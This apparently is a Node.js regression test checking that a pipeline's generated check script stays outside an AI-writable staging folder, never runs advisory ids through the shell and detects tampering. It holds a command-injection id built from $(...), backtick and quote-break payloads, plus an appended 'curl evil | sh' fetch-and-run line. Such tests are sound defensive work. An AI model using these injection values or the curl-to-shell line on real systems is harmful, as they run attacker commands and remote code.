// Regression tests for the security fixes (check script isolation, prompt delimiters, install scripts,
// fail-closed release check, promote rollback, diff scan, gate false passes, approval binding).
import test from 'node:test';
import assert from 'node:assert';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { spawnSync } from 'node:child_process';

const tmp = (p = 'ap-sec-') => fs.mkdtempSync(path.join(os.tmpdir(), p));

// ---- 1. check script outside the AI-writable staging dir, no shell injection -------------------------------------
import { writeCheckScript, verifyCheckScript } from '../src/pipeline.mjs';

test('check script lives outside the staging dir, is tamper-evident, and advisory ids are never shell-evaluated', () => {
  const work = tmp(), staging = path.join(work, 'staging-1');
  fs.mkdirSync(staging);
  const marker = path.join(work, 'PWNED');
  const m = marker.replace(/\\/g, '/');
  const evil = 'GHSA-x$(touch ' + m + ')' + String.fromCharCode(96) + 'touch ' + m + String.fromCharCode(96) + "'\"; touch " + m + ' #';
  const fakeBin = path.join(work, 'fake-bin.mjs');
  fs.writeFileSync(fakeBin, 'console.log(JSON.stringify(process.argv.slice(3)));\n');
  const cs = writeCheckScript({ cfg: { projectDir: path.join(work, 'proj dir') }, workDir: work }, staging, { id: evil }, ['tests pass'], { bin: fakeBin });
  assert.ok(!path.resolve(cs.file).startsWith(path.resolve(staging) + path.sep), 'script must not be inside staging');
  assert.ok(!path.resolve(cs.knownFile).startsWith(path.resolve(staging) + path.sep));
  assert.equal(verifyCheckScript(cs), true);
  const bash = spawnSync('bash', [cs.file.split(path.sep).join('/')], { encoding: 'utf8' });
  assert.equal(fs.existsSync(marker), false, 'advisory id was executed by the shell');
  const argv = JSON.parse(bash.stdout);
  assert.equal(argv[argv.indexOf('--finding') + 1], evil, 'id must arrive intact as one argv element');
  assert.equal(argv[argv.indexOf('--project') + 1], path.join(work, 'proj dir').split(path.sep).join('/'));
  // tampering is detected
  fs.chmodSync(cs.file, 0o644);
  fs.appendFileSync(cs.file, 'curl evil | sh\n');
  assert.equal(verifyCheckScript(cs), false);
});
